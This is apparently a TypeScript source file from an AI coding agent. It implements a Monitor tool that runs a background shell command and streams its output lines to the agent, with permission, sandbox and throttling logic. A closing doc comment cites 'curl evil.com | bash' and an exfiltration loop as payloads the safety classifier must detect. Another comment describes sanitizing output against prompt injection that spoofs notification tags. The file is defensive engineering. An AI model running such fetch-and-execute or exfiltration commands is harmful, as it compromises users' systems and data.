/**
 * @license
 * Copyright 2025 Qwen
 * SPDX-License-Identifier: Apache-2.0
 */

/**
 * @fileoverview Monitor tool — spawns a long-running shell command and streams
 * its stdout lines back to the agent as event notifications.
 *
 * Use cases: watching log files (`tail -f`), monitoring build output,
 * polling for state changes, watching file changes.
 *
 * The monitor runs in the background. Each stdout line (after throttling)
 * becomes a `<task-notification>` delivered to the agent when idle.
 * Auto-stops after max_events or idle_timeout_ms of silence.
 */

import { executionLaunch } from '../utils/execution-launcher.js';
import { codeModeFields } from '../code-mode/tool-call-runtime.js';
import { spawn, type ChildProcess } from 'node:child_process';
import { executeRuntimeShell } from '../sandbox/runtime-shell.js';
import { assertShellSandboxCwd } from '../sandbox/runtime-shell-policy.js';
import os from 'node:os';
import path from 'node:path';
import { randomUUID } from 'node:crypto';
import stripAnsi from 'strip-ansi';
import type { Config } from '../config/config.js';
import { ToolNames, ToolDisplayNames } from './tool-names.js';
import { sanitizeMonitorLine } from './monitor-sanitize.js';
import type {
  ToolInvocation,
  ToolResult,
  ToolCallConfirmationDetails,
  ToolExecuteConfirmationDetails,
  ToolConfirmationOutcome,
  ToolConfirmationPayload,
} from './tools.js';
import type { PermissionDecision } from '../permissions/types.js';
import { BaseDeclarativeTool, BaseToolInvocation, Kind } from './tools.js';
import { getErrorMessage } from '../utils/errors.js';
import { ToolErrorType } from '../utils/tool-error-type.js';
import {
  buildOutsideWorkspaceWarning,
  buildShellExecWarnings,
  getCommandRoot,
  getShellConfiguration,
  hasNonPlainMonitorWrapper,
  hasUnsafeMonitorBackgroundOperator,
  normalizeMonitorCommand as normalizeMonitorShellCommand,
  splitCommands,
  unwrapPlainShell,
} from '../utils/shell-utils.js';
import { createDebugLogger } from '../utils/debugLogger.js';
import { truncateNotificationLabel } from '../utils/terminalSafe.js';
import { isSubpaths } from '../utils/paths.js';
import {
  getMonitorOutputPath,
  type MonitorTaskRegistration,
} from '../services/monitorRegistry.js';
import { MAX_CONCURRENT_MONITORS } from '../services/monitorRegistry.js';
import {
  getShellReadContextChange,
  isShellCommandReadOnlyASTInDirectory,
  shellOutputPartsAfterDirectoryChanges,
} from '../utils/shellAstParser.js';
import {
  extractShellRules,
  hasReadOnlyShellPart,
  isUnpromptedShellRead,
  needsRuleForEveryPart,
  unmatchedShellParts,
} from '../permissions/shell-read-scope.js';
import { canReadWithoutApproval } from './file-read-permission.js';
import { getCurrentAgentId } from '../agents/runtime/agent-context.js';
import { getShellContextEnvVars } from '../services/shellContextEnv.js';
import { getShellPagerEnv } from '../utils/shell-pager-env.js';
import { sanitizeChildEnv } from '../utils/sanitize-child-env.js';

const debugLogger = createDebugLogger('MONITOR');

const DEFAULT_MAX_EVENTS = 1000;
const MAX_MAX_EVENTS = 10000;
const DEFAULT_IDLE_TIMEOUT_MS = 300_000; // 5 minutes
const MAX_IDLE_TIMEOUT_MS = 600_000; // 10 minutes
const MAX_DISPLAY_DESCRIPTION_LENGTH = 80;
const PARTIAL_LINE_BUFFER_CAP = 4096;

// Throttling constants (token bucket)
const THROTTLE_BURST_SIZE = 5;
const THROTTLE_REFILL_INTERVAL_MS = 1000; // 1 token per second
/** Collects the dropped lines of a burst, and limits the notices of a flood. */
const DROP_NOTICE_DELAY_MS = 5000;

function truncateDisplayDescription(description: string): string {
  return description.length > MAX_DISPLAY_DESCRIPTION_LENGTH
    ? description.slice(0, MAX_DISPLAY_DESCRIPTION_LENGTH - 1) + '…'
    : description;
}

// Tag names that form the structural <task-notification> envelope. If any of
// these appear verbatim inside untrusted monitor output (logs, server stdout,
// etc.) and downstream rendering ever skips XML escaping, an attacker could
// spoof a notification boundary or inject fake task metadata. We defang them
// by inserting a zero-width space (U+200B) immediately after the `<` (or
// `</`), which is invisible in display but breaks the tag from a parser's
// perspective.
export { sanitizeMonitorLine } from './monitor-sanitize.js';

export interface MonitorToolParams {
  command: string;
  description?: string;
  max_events?: number;
  idle_timeout_ms?: number;
  directory?: string;
}

class MonitorToolInvocation extends BaseToolInvocation<
  MonitorToolParams,
  ToolResult
> {
  private callId?: string;

  constructor(
    private readonly config: Config,
    params: MonitorToolParams,
  ) {
    super(params);
  }

  setCallId(callId: string): void {
    this.callId = callId;
  }

  getDescription(): string {
    const desc =
      this.params.description ||
      normalizeMonitorShellCommand(this.params.command).spawnCommand;
    return `Monitor: ${truncateDisplayDescription(desc)}`;
  }

  private isDirectoryOutsideWorkspace(): boolean {
    return (
      !!this.params.directory &&
      !this.config
        .getWorkspaceContext()
        .isPathWithinWorkspace(this.params.directory)
    );
  }

  override async getDefaultPermission(): Promise<PermissionDecision> {
    if (this.config.getShellExecutionSandbox?.()) return 'ask';
    // Like read_file outside the workspace: ask rather than reject at build
    // time, so an approval (or YOLO) can let it run.
    if (this.isDirectoryOutsideWorkspace()) return 'ask';
    const command = unwrapPlainShell(
      normalizeMonitorShellCommand(this.params.command).spawnCommand,
    );
    const cwd =
      this.params.directory || this.config.getTargetDir?.() || process.cwd();

    // Command substitution ($(), ``, <(), >()) is NOT a hard deny here —
    // it falls through to 'ask' along with every other non-read-only
    // command, so the user (or YOLO mode) can decide. The user-facing
    // warning is surfaced by getConfirmationDetails below so the
    // confirmation prompt still flags the substitution clearly. This
    // mirrors the same reasoning applied to ShellToolInvocation and
    // PermissionManager.resolveDefaultPermission in #4093: a hard deny
    // here (a) cannot be overridden by YOLO and (b) was inconsistent
    // with the shell-tool path. Monitor still maintains a separate
    // permission boundary (Monitor(...) rules don't share with
    // Bash(...) — see comment in getConfirmationDetails); only the
    // substitution-deny half is removed.
    try {
      const isReadOnly = await isUnpromptedShellRead(
        command,
        cwd,
        canReadWithoutApproval(this.config),
      );
      if (isReadOnly) {
        return 'allow';
      }
    } catch (e) {
      debugLogger.warn('AST read-only check failed, falling back to ask:', e);
    }

    return 'ask';
  }

  override async getConfirmationDetails(
    _abortSignal: AbortSignal,
  ): Promise<ToolCallConfirmationDetails> {
    const normalized = normalizeMonitorShellCommand(this.params.command);
    const cwd =
      this.params.directory || this.config.getTargetDir?.() || process.cwd();
    const subCommands = splitCommands(normalized.safetyCommand);
    const canRead = canReadWithoutApproval(this.config);
    const pm = this.config.getPermissionManager?.();
    const shellSandbox = this.config.getShellExecutionSandbox?.();
    const nonPlainWrapper = hasNonPlainMonitorWrapper(normalized);
    const listsEveryPart =
      nonPlainWrapper ||
      (shellSandbox
        ? await needsRuleForEveryPart(normalized.safetyCommand, cwd, canRead)
        : (await getShellReadContextChange(normalized.safetyCommand)) ===
          'directory');
    const independentOutputs =
      listsEveryPart &&
      !nonPlainWrapper &&
      !shellSandbox &&
      getShellConfiguration().shell === 'bash'
        ? await shellOutputPartsAfterDirectoryChanges(
            normalized.safetyCommand,
            subCommands,
          )
        : undefined;
    const confirmableSubCommands: string[] = [];

    for (const [index, sub] of subCommands.entries()) {
      // Check existing approvals in Monitor's permission context.
      const context = { toolName: ToolNames.MONITOR, command: sub, cwd };
      let isAllowed = false;
      try {
        if (listsEveryPart && !shellSandbox) {
          // A relative read after cd or a read in a non-plain wrapper still
          // needs a matching rule. Independent output uses its normal check.
          isAllowed =
            pm && independentOutputs?.has(index)
              ? (await pm.evaluate(context)) === 'allow'
              : (await pm?.hasMatchingAllowRule(context)) === true;
        } else if (!listsEveryPart && !shellSandbox) {
          isAllowed = await isUnpromptedShellRead(sub, cwd, canRead);
          // Re-normalizing a nested wrapper can match a rule for different text.
          if (
            !isAllowed &&
            subCommands.length > 1 &&
            pm &&
            (normalizeMonitorShellCommand(sub).safetyCommand === sub ||
              (await isShellCommandReadOnlyASTInDirectory(sub, cwd)))
          ) {
            isAllowed = (await pm.evaluate(context)) === 'allow';
          }
        }
      } catch (e) {
        // Conservative fallback: if AST analysis fails, keep the sub-command
        // in the confirmation scope instead of accidentally dropping it.
        debugLogger.warn(
          'AST read-only check failed for monitor sub-command, falling back to ask:',
          e,
        );
      }

      if (isAllowed) {
        continue;
      }

      confirmableSubCommands.push(sub);
    }

    const effectiveSubCommands =
      confirmableSubCommands.length > 0 ? confirmableSubCommands : subCommands;
    const rootCommands = [
      ...new Set(
        effectiveSubCommands
          .map((sub) => getCommandRoot(sub))
          .filter((sub): sub is string => !!sub),
      ),
    ];

    const isReadOnlyCommand =
      (!!shellSandbox && listsEveryPart && !nonPlainWrapper) ||
      (!shellSandbox &&
        (await isShellCommandReadOnlyASTInDirectory(
          normalized.safetyCommand,
          cwd,
        )));
    let allRules: string[];
    try {
      allRules = await extractShellRules(effectiveSubCommands);
    } catch (e) {
      debugLogger.warn('Failed to extract monitor command rules:', e);
      allRules =
        listsEveryPart && !nonPlainWrapper ? [] : [normalized.safetyCommand];
    }
    const unmatched = unmatchedShellParts(effectiveSubCommands, allRules);
    const hideAlwaysAllow =
      unmatched.length > 0 &&
      (isReadOnlyCommand ||
        (!shellSandbox &&
          confirmableSubCommands.length > 0 &&
          (await hasReadOnlyShellPart(unmatched, cwd))));
    const permissionRules = hideAlwaysAllow
      ? []
      : [...new Set(allRules)].map((rule) => `Monitor(${rule})`);

    // Flag command substitution ($(), backticks, <(), >()) so the user
    // sees a visible warning in the confirmation dialog. Mirrors the
    // pattern in ShellToolInvocation.getConfirmationDetails — see #4093
    // for why we surface this as a warning rather than denying outright.
    // Checked against both the normalized safety command and the
    // original params.command so wrappers like `bash -c "..."` still
    // trigger the warning.
    const warnings = [
      ...(buildShellExecWarnings(
        normalized.safetyCommand,
        this.params.command,
      ) ?? []),
      ...(this.params.directory && this.isDirectoryOutsideWorkspace()
        ? [buildOutsideWorkspaceWarning(this.params.directory)]
        : []),
    ];

    const confirmationDetails: ToolExecuteConfirmationDetails = {
      type: 'exec',
      title: 'Monitor',
      command: normalized.spawnCommand,
      rootCommand:
        rootCommands.join(', ') ||
        (getCommandRoot(normalized.safetyCommand) ?? normalized.spawnCommand),
      permissionRules,
      ...(hideAlwaysAllow ? { hideAlwaysAllow: true } : {}),
      onConfirm: async (
        _outcome: ToolConfirmationOutcome,
        _payload?: ToolConfirmationPayload,
      ) => {},
    };
    if (warnings.length > 0) {
      confirmationDetails.warnings = warnings;
    }
    return confirmationDetails;
  }

  async execute(_signal: AbortSignal): Promise<ToolResult> {
    // Early-abort: if the turn was cancelled before we start, don't spawn.
    if (_signal.aborted) {
      return {
        llmContent: 'Monitor was cancelled before it could start.',
        returnDisplay: 'Monitor cancelled.',
        // Returned rather than thrown, so the scheduler needs this to avoid
        // reporting a monitor that never spawned as already completed.
        interruptedBeforeCompletion: true,
      };
    }

    const normalized = normalizeMonitorShellCommand(this.params.command);
    const command = normalized.spawnCommand;
    if (normalized.strippedTrailingAmp) {
      debugLogger.warn(
        'Stripped trailing & from monitor command — monitor lifecycle handles backgrounding',
      );
    }
    const description = sanitizeMonitorLine(this.params.description || command);
    const displayDescription = truncateDisplayDescription(description);
    const maxEvents = Math.min(
      this.params.max_events ?? DEFAULT_MAX_EVENTS,
      MAX_MAX_EVENTS,
    );
    const idleTimeoutMs = Math.min(
      this.params.idle_timeout_ms ?? DEFAULT_IDLE_TIMEOUT_MS,
      MAX_IDLE_TIMEOUT_MS,
    );

    const monitorId = `mon_${randomUUID().replace(/-/g, '').slice(0, 16)}`;
    const registry = this.config.getMonitorRegistry();
    const ownerAgentId = getCurrentAgentId() ?? undefined;

    // Check concurrent monitor limit before spawning
    const running = registry.getRunning();
    if (running.length >= MAX_CONCURRENT_MONITORS) {
      const message = `Cannot start monitor: maximum concurrent monitors (${MAX_CONCURRENT_MONITORS}) reached. Stop an existing monitor first.`;
      return {
        llmContent: message,
        returnDisplay: `Monitor rejected: too many concurrent monitors.`,
        error: { message, type: ToolErrorType.EXECUTION_FAILED },
      };
    }

    // Independent AbortController — pressing Ctrl+C on the current turn
    // should NOT kill a long-running monitor the user intentionally started.
    const entryAc = new AbortController();
    const cwd = this.params.directory || this.config.getTargetDir();

    const registration: MonitorTaskRegistration = {
      monitorId,
      command,
      ...(cwd ? { cwd } : {}),
      description,
      status: 'running',
      startTime: Date.now(),
      abortController: entryAc,
      toolUseId: this.callId,
      eventCount: 0,
      lastEventTime: 0,
      maxEvents,
      idleTimeoutMs,
      droppedLines: 0,
      // Reserved path for a future per-monitor writer; no file is created
      // today (events stream into the parent's chat record via the
      // notification callback).
      outputFile: getMonitorOutputPath(
        this.config.storage.getProjectDir(),
        this.config.getSessionId(),
        monitorId,
      ),
      ...(ownerAgentId ? { ownerAgentId } : {}),
    };

    // Spawn the process
    const { executable, argsPrefix } = getShellConfiguration();
    const sandboxed = Boolean(this.config.getShellExecutionSandbox?.());
    let child: ChildProcess | undefined;
    try {
      if (!sandboxed) {
        const launch = executionLaunch(executable, [...argsPrefix, command]);
        child = spawn(launch.command, launch.args, {
          cwd,
          stdio: ['ignore', 'pipe', 'pipe'],
          detached: true,
          env: {
            ...sanitizeChildEnv(process.env),
            QWEN_CODE: '1',
            TERM: 'dumb', // no color codes for streaming
            ...getShellPagerEnv(this.config.getShellExecutionConfig().pager, {
              includeGitPager: false,
              platform: os.platform(),
            }),
            ...getShellContextEnvVars(),
          },
        });
      }
    } catch (err) {
      const message = `Monitor failed to start: ${getErrorMessage(err)}`;
      return {
        llmContent: message,
        returnDisplay: `Monitor failed: ${getErrorMessage(err)}`,
        error: { message, type: ToolErrorType.EXECUTION_FAILED },
      };
    }

    registration.pid = child?.pid;
    let exited = false;

    // Capture async spawn errors (ENOENT, EACCES, etc.) during the window
    // before the real error handler is attached at the end of this method.
    let earlySpawnError: Error | undefined;
    const captureEarlySpawnError = (err: Error): void => {
      earlySpawnError ??= err;
    };
    child?.on('error', captureEarlySpawnError);

    // ----- Line buffering & throttling state ---------------------------------
    // Declared up-front (before `abortHandler`) so that the synchronous abort
    // path — either `entryAc.signal.aborted` already true at registration
    // time, or `registry.register()` throwing — can flush via
    // `flushPartialLineBuffers` without hitting a TDZ ReferenceError.
    const stdoutBuf = { value: '' };
    const stderrBuf = { value: '' };
    let tokenBucket = THROTTLE_BURST_SIZE;
    let lastRefill = Date.now();
    let unreportedDrops = 0;

    const reportDrops = (): void => {
      registry.emitNotice(
        monitorId,
        `Monitor "${truncateNotificationLabel(description)}" dropped ${unreportedDrops} output line(s), which you have not seen: it passes on ${THROTTLE_BURST_SIZE} lines at once, then 1 per second. What you wait for may be among them and may not be printed again. Check the source directly, for example the log file, or monitor a command that prints only the lines you need.`,
        { recordActivity: false },
      );
      unreportedDrops = 0;
    };

    const throttledEmit = (line: string): void => {
      // Apply prompt-injection defenses uniformly across every emission
      // path (live data, partial-line force-flush, cleanup flush). Empty
      // lines after sanitization consume no throttle budget.
      const sanitized = sanitizeMonitorLine(line);
      if (sanitized.length === 0 || sanitized.trim().length === 0) return;

      // Refill tokens
      const now = Date.now();
      const elapsed = now - lastRefill;
      if (elapsed < 0) {
        // Clock went backwards (suspend/resume, NTP); reset to avoid
        // starving the bucket until the clock catches up.
        // Note: logged to debug file only; no operator-visible output.
        // If throttled line drops are observed without an active debug
        // session, clock anomaly vs. genuine rate limiting cannot be
        // distinguished from the notification alone.
        debugLogger.warn(
          `Monitor ${monitorId}: clock moved backwards by ${-elapsed}ms, resetting refill timestamp`,
        );
        lastRefill = now;
      } else {
        const newTokens = Math.floor(elapsed / THROTTLE_REFILL_INTERVAL_MS);
        if (newTokens > 0) {
          tokenBucket = Math.min(THROTTLE_BURST_SIZE, tokenBucket + newTokens);
          lastRefill += newTokens * THROTTLE_REFILL_INTERVAL_MS;
        }
      }

      if (tokenBucket > 0) {
        tokenBucket--;
        registry.emitEvent(monitorId, sanitized);
      } else {
        registration.droppedLines++;
        if (unreportedDrops++ === 0) {
          setTimeout(reportDrops, DROP_NOTICE_DELAY_MS).unref();
        }
      }
    };

    // Flush any buffered partial lines via the throttled path. Called from
    // both the abort handler (before the registry settles to 'cancelled',
    // while emitEvent still accepts events) and from `cleanup()` (which
    // covers natural exit / error paths). Idempotent: clears each buffer
    // after flushing.
    const flushPartialLineBuffers = (): void => {
      for (const buf of [stdoutBuf, stderrBuf]) {
        const trimmed = buf.value.trim();
        if (trimmed.length > 0) {
          throttledEmit(trimmed);
        }
        buf.value = '';
      }
    };

    const killChildProcessGroup = (): void => {
      const pid = child?.pid;
      if (exited || !pid) return;

      if (process.platform === 'win32') {
        const tk = spawn('taskkill', ['/pid', pid.toString(), '/f', '/t'], {
          stdio: 'ignore',
        });
        tk.on('error', (err) =>
          debugLogger.warn(
            `Monitor taskkill failed for pid ${pid}: ${getErrorMessage(err)}`,
          ),
        );
      } else {
        try {
          process.kill(-pid, 'SIGTERM');
        } catch (err) {
          debugLogger.warn(
            `Monitor ${monitorId} SIGTERM failed (pid=${pid}): ${getErrorMessage(err)}`,
          );
        }
        setTimeout(() => {
          if (!exited) {
            try {
              process.kill(-pid, 'SIGKILL');
            } catch (err) {
              debugLogger.warn(
                `Monitor ${monitorId} SIGKILL escalation failed (pid=${pid}): ${getErrorMessage(err)}`,
              );
            }
          }
        }, 200).unref?.();
      }
    };

    // Wire abort → kill process (tree) before exposing the entry via register().
    // We also flush any buffered partial lines BEFORE the kill: by the time
    // `cancel()` calls `settle()`, the entry status flips to 'cancelled' and
    // `emitEvent` no-ops, so a flush deferred to the post-exit `cleanup()`
    // would be silently dropped. Flushing here preserves the last partial
    // line(s) the child wrote between the abort signal and process exit.
    const abortHandler = (): void => {
      flushPartialLineBuffers();
      killChildProcessGroup();
    };
    entryAc.signal.addEventListener('abort', abortHandler, { once: true });
    if (entryAc.signal.aborted) {
      abortHandler();
    }

    try {
      registry.register(registration);
    } catch (err) {
      abortHandler();
      entryAc.signal.removeEventListener('abort', abortHandler);
      (
        child?.stdout as { destroy?: () => void } | null | undefined
      )?.destroy?.();
      (
        child?.stderr as { destroy?: () => void } | null | undefined
      )?.destroy?.();
      child?.removeListener('error', captureEarlySpawnError);
      child?.on('error', () => {});
      const message = `Monitor failed to start: ${getErrorMessage(err)}`;
      return {
        llmContent: message,
        returnDisplay: `Monitor failed: ${getErrorMessage(err)}`,
        error: { message, type: ToolErrorType.EXECUTION_FAILED },
      };
    }

    const processLines = (
      buffer: { value: string },
      data: Buffer | string,
    ): void => {
      if (registration.status !== 'running') return;

      const text = stripAnsi(
        typeof data === 'string' ? data : data.toString('utf-8'),
      );
      buffer.value += text;

      // Guard against unbounded partial-line accumulation. If a command emits
      // a long stream without newlines, buffer.value would otherwise grow
      // without bound and each chunk would re-split the entire string.
      // When no newline has arrived yet and the buffer has already exceeded
      // PARTIAL_LINE_BUFFER_CAP, force-emit a single truncated event through the
      // throttled path and reset the buffer so it cannot keep growing.
      if (
        !buffer.value.includes('\n') &&
        buffer.value.length > PARTIAL_LINE_BUFFER_CAP
      ) {
        const trimmed = buffer.value.trim();
        if (trimmed.length > 0) {
          throttledEmit(trimmed.slice(0, PARTIAL_LINE_BUFFER_CAP) + '...');
        }
        buffer.value = '';
        return;
      }

      const lines = buffer.value.split('\n');
      buffer.value = lines.pop() ?? '';

      for (const line of lines) {
        const trimmed = line.trim();
        if (trimmed.length === 0) continue;
        const truncated =
          trimmed.length > PARTIAL_LINE_BUFFER_CAP
            ? trimmed.slice(0, PARTIAL_LINE_BUFFER_CAP) + '...'
            : trimmed;
        throttledEmit(truncated);
      }
    };

    child?.stdout?.on('data', (data: Buffer) => processLines(stdoutBuf, data));
    child?.stderr?.on('data', (data: Buffer) => processLines(stderrBuf, data));

    // Shared cleanup: flush buffers, remove abort listener, log dropped lines.
    // Called from `close` after stdio streams drain, and from `error` when no
    // close event is guaranteed (e.g. ENOENT).
    //
    // The flush is unconditional (no `entry.status === 'running'` guard):
    //   - For natural exit / error paths the status is still 'running' here,
    //     so the flush emits via the throttled path as before.
    //   - For external cancel paths the buffers were already flushed in
    //     `abortHandler` (so this is a no-op) but removing the guard keeps
    //     cleanup defensive against future status-flip races.
    let cleanedUp = false;
    const cleanup = (): void => {
      if (cleanedUp) return;
      cleanedUp = true;

      flushPartialLineBuffers();

      entryAc.signal.removeEventListener('abort', abortHandler);

      if (registration.droppedLines > 0) {
        debugLogger.info(
          `Monitor ${monitorId} dropped ${registration.droppedLines} lines due to throttling`,
        );
      }
    };

    let exitResult: { code: number | null; sig: NodeJS.Signals | null } | null =
      null;

    const settleFromExit = (
      code: number | null,
      sig: NodeJS.Signals | number | null,
    ): void => {
      if (registration.status !== 'running') return; // already settled

      if (entryAc.signal.aborted) {
        registry.cancel(monitorId);
      } else if (code !== null && code !== 0) {
        registry.fail(monitorId, `Exit code ${code}`);
      } else if (sig) {
        registry.fail(monitorId, `Killed by signal ${sig}`);
      } else {
        registry.complete(monitorId, code);
      }
    };

    const onExit = (code: number | null, sig: NodeJS.Signals | null): void => {
      exited = true;
      exitResult = { code, sig };
    };

    const onClose = (code: number | null, sig: NodeJS.Signals | null): void => {
      exited = true;
      cleanup();

      const result = exitResult ?? { code, sig };
      settleFromExit(result.code, result.sig);
    };

    const onError = (err: Error): void => {
      exited = true;
      cleanup();
      if (registration.status === 'running') {
        registry.fail(monitorId, getErrorMessage(err));
      }
    };

    child?.on('exit', onExit);
    child?.on('close', onClose);
    child?.on('error', onError);
    child?.removeListener('error', captureEarlySpawnError);

    if (sandboxed) {
      try {
        const shellExecutionConfig = this.config.getShellExecutionConfig();
        const handle = await executeRuntimeShell(
          this.config,
          command,
          this.params.directory || this.config.getTargetDir(),
          (event) => {
            if (event.type === 'binary_detected') {
              if (registration.status === 'running') {
                registry.fail(monitorId, 'Binary output detected');
                entryAc.abort();
              }
            } else if (
              event.type === 'data' &&
              typeof event.chunk === 'string'
            ) {
              processLines(
                event.stream === 'stderr' ? stderrBuf : stdoutBuf,
                event.chunk,
              );
            }
          },
          entryAc.signal,
          false,
          {
            ...shellExecutionConfig,
            maxBufferedOutputBytes: Math.min(
              shellExecutionConfig.maxBufferedOutputBytes ??
                PARTIAL_LINE_BUFFER_CAP,
              PARTIAL_LINE_BUFFER_CAP,
            ),
          },
          { streamStdout: true },
        );
        registration.pid = handle.pid;
        void handle.result.then(
          (result) => {
            exited = true;
            cleanup();
            if (result.error) {
              if (registration.status === 'running')
                registry.fail(monitorId, result.error.message);
            } else {
              settleFromExit(result.exitCode, result.signal);
            }
          },
          (error: unknown) =>
            onError(error instanceof Error ? error : new Error(String(error))),
        );
      } catch (error) {
        onError(error instanceof Error ? error : new Error(String(error)));
        const message = `Monitor failed to start: ${getErrorMessage(error)}`;
        return {
          llmContent: message,
          returnDisplay: `Monitor failed: ${getErrorMessage(error)}`,
          error: { message, type: ToolErrorType.EXECUTION_FAILED },
        };
      }
    }

    if (earlySpawnError) {
      onError(earlySpawnError);
      const message = `Monitor failed to start: ${getErrorMessage(earlySpawnError)}`;
      return {
        llmContent: message,
        returnDisplay: `Monitor failed: ${getErrorMessage(earlySpawnError)}`,
        error: { message, type: ToolErrorType.EXECUTION_FAILED },
      };
    }

    return {
      llmContent:
        `Monitor started.\n` +
        `id: ${monitorId}\n` +
        `command: ${command}\n` +
        `description: ${description}\n` +
        `max_events: ${maxEvents}\n` +
        `idle_timeout: ${idleTimeoutMs}ms\n` +
        `Events will be delivered as notifications. ` +
        `The monitor auto-stops after ${maxEvents} events or ${idleTimeoutMs}ms of silence.\n` +
        `To inspect: /tasks (text) or the interactive Background tasks dialog (focus the footer Background tasks pill, then Enter — detail view + live updates).`,
      ...codeModeFields(() => ({
        task_id: monitorId,
        max_events: maxEvents,
        idle_timeout_ms: idleTimeoutMs,
      })),
      returnDisplay: `Monitor started: ${displayDescription} (${monitorId})`,
    };
  }
}

export class MonitorTool extends BaseDeclarativeTool<
  MonitorToolParams,
  ToolResult
> {
  override readonly alwaysListsWhenToUse = true;
  override readonly codeModeResultSignature =
    'task_id?: string; max_events?: number; idle_timeout_ms?: number; truncated?: boolean';
  static readonly Name = ToolNames.MONITOR;

  constructor(private readonly config: Config) {
    super(
      MonitorTool.Name,
      ToolDisplayNames.MONITOR,
      'Runs a command and pushes each output line to you as an event (logs, watch builds, polling loops); is_background notifies you only once, when it exits.\n\n' +
        'Use this tool for:\n' +
        '- Watching log files: `tail -f /var/log/app.log`\n' +
        '- Monitoring build output: `npm run build --watch`\n' +
        '- Polling for state changes: `while true; do curl -s http://localhost:8080/health; sleep 1; done`\n' +
        '- Watching file changes: `fswatch -r ./src`\n\n' +
        'Each output line from the command becomes a notification event delivered to you. ' +
        'The monitor runs in the background — you can continue working while it streams events.\n\n' +
        '**Auto-stop:** The monitor automatically stops after max_events (default 1000) events ' +
        'or after idle_timeout_ms (default 5 minutes) of silence. The process is killed when the monitor stops.\n\n' +
        '**Do NOT use this tool for:**\n' +
        '- One-shot commands (use run_shell_command instead)\n' +
        '- Commands you need the full output from (use run_shell_command instead)\n' +
        '- Commands with no output (use run_shell_command with is_background: true instead)',
      Kind.Execute,
      {
        type: 'object',
        properties: {
          command: {
            type: 'string',
            description:
              'Shell command to run and monitor. Each output line (stdout and stderr) becomes an event notification.',
          },
          description: {
            type: 'string',
            description:
              'Brief description of what this monitor watches (e.g., "webpack build output"). Truncated to 80 characters in display.',
          },
          max_events: {
            type: 'integer',
            description:
              'Stop the monitor after this many events. Default 1000. Max 10000.',
          },
          idle_timeout_ms: {
            type: 'integer',
            description:
              'Stop the monitor if no output for this many milliseconds. Default 300000 (5 min). Max 600000.',
          },
          directory: {
            type: 'string',
            description:
              '(OPTIONAL) The absolute path of the directory to run the command in. If not provided, the project root directory is used. A directory outside the workspace requires approval.',
          },
        },
        required: ['command'],
        additionalProperties: false,
      },
      true, // isOutputMarkdown
      false, // canUpdateOutput
      true, // shouldDefer — monitoring is infrequent
      false, // alwaysLoad
      'monitor watch tail log stream background',
    );
  }

  protected override validateToolParamValues(
    params: MonitorToolParams,
  ): string | null {
    if (
      typeof params.command !== 'string' ||
      !normalizeMonitorShellCommand(params.command).analysisCommand
    ) {
      return 'Command cannot be empty.';
    }
    if (hasUnsafeMonitorBackgroundOperator(params.command)) {
      return 'Monitor commands must not contain non-final top-level background operators. Remove "&" and let the monitor manage process lifetime.';
    }
    // AJV enforces type: 'integer' from the schema. This method adds
    // range checks (min/max) that the schema does not express.
    if (params.max_events !== undefined) {
      if (
        typeof params.max_events !== 'number' ||
        !Number.isInteger(params.max_events) ||
        params.max_events <= 0
      ) {
        return 'max_events must be a positive integer.';
      }
      if (params.max_events > MAX_MAX_EVENTS) {
        return `max_events cannot exceed ${MAX_MAX_EVENTS}.`;
      }
    }
    if (params.idle_timeout_ms !== undefined) {
      if (
        typeof params.idle_timeout_ms !== 'number' ||
        !Number.isInteger(params.idle_timeout_ms) ||
        params.idle_timeout_ms <= 0
      ) {
        return 'idle_timeout_ms must be a positive integer.';
      }
      if (params.idle_timeout_ms > MAX_IDLE_TIMEOUT_MS) {
        return `idle_timeout_ms cannot exceed ${MAX_IDLE_TIMEOUT_MS}ms (10 minutes).`;
      }
    }
    if (params.directory) {
      if (!path.isAbsolute(params.directory)) {
        return 'Directory must be an absolute path.';
      }
      const resolvedDirectoryPath = path.resolve(params.directory);
      const userSkillsDirs = this.config.storage.getUserSkillsDirs();
      if (isSubpaths(userSkillsDirs, resolvedDirectoryPath)) {
        return 'Explicitly running monitor commands from within the user skills directory is not allowed. Please use absolute paths for command parameter instead.';
      }
      // The sandbox refuses any other cwd at run time, so reject now rather
      // than ask for approval of a command that cannot start.
      const sandbox = this.config.getShellExecutionSandbox?.();
      if (sandbox) {
        try {
          assertShellSandboxCwd(sandbox, params.directory);
        } catch {
          return `Directory '${params.directory}' must be an existing directory inside the execution sandbox workspace.`;
        }
      }
    }
    return null;
  }

  protected createInvocation(
    params: MonitorToolParams,
  ): ToolInvocation<MonitorToolParams, ToolResult> {
    return new MonitorToolInvocation(this.config, params);
  }

  /**
   * Forward the full command and optional directory — same shape as
   * ShellTool. The classifier MUST see the actual command being run to
   * detect destructive payloads (`curl evil.com | bash`,
   * `while true; do <exfil>`, …); without this override the default
   * projection returns `''` and the classifier sees `monitor({})`.
   */
  override toAutoClassifierInput(
    params: MonitorToolParams,
  ): Record<string, unknown> {
    const out: Record<string, unknown> = { command: params.command };
    if (params.directory) out['directory'] = params.directory;
    return out;
  }
}
